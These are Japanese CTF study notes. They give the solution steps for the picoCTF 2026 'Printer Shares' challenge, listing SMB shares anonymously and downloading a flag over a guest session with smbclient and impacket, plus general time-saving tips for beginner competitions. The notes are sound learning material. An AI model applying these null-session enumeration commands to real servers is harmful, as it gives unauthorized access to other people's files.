- 解法: 匿名（null セッション）で共有の一覧を出し、ゲストで読める共有に入って、ファイルを get する。
- コマンドの要点:
  - `smbclient -p PORT -L //HOST -N`
  - `smbclient -p PORT //HOST/shares -N -c 'ls; get flag.txt'`
  - impacket なら `smbclient.py -port PORT guest@HOST`
- 落とし穴: `-p`（ポート）を付け忘れて 445 に行き、つながらない。共有の名前は大文字と小文字を区別しないが、ファイル名にはスペースがあることがあるので、クォートで囲む。pcap から SMB を取り出す型は、既存カード（246）を参照する。
- 出典:
  - picoCTF 2026 Printer Shares: https://github.com/Cajac/picoCTF-Writeups/blob/main/picoCTF_2026/General_Skills/Printer_Shares.md

---

## 初心者向けの大会で時間を浪費しやすい点（picoCTF の writeup から共通して読み取れること）

- まず `grep -raoE 'picoCTF\{[^}]*\}'`（大会の flag の書式に置き換える）と `strings` を試す。初級の問題の多くは、ここで解ける。
- 配布スクリプトのソースを最後まで読む前に道具を探し始めると、時間を失う。picoCTF の中級の問題の多くは、ソースに答えの手順が書いてある。
- 答えの書式（10 進か 16 進か、`0x` の有無、ゼロ埋め、大文字か小文字か）を間違えて提出し直す例が多い。問題文の例に合わせる。
- インスタンス型の問題では、起動し直すとポートと flag が変わる。古いポートに接続し続けない。他人の writeup の flag をそのまま出さない（問題ごとに違う）。
- 画像を拡大する、ネストしたディレクトリに `cd` を繰り返す、長い文字列をコピペする、といった手作業は、スクリプトの 1 行に置き換える。
